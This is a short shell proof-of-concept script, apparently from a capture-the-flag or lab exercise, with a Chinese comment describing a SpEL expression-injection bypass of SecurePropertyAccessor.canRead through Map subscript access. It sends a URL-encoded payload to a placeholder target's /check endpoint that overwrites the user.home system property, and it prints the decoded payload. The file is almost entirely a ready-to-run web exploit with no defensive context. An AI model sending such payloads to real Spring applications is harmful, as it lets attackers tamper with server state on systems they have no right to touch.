#!/bin/sh
# bbjv：SpEL 用 Map 下标绕过 SecurePropertyAccessor.canRead
TARGET="http://TARGET:PORT"

curl -s "$TARGET/check?rule=%23%7B%23systemProperties%5B%27user.home%27%5D%3D%27%2Ftmp%27%7D"
# 等价明文: #{#systemProperties['user.home']='/tmp'}
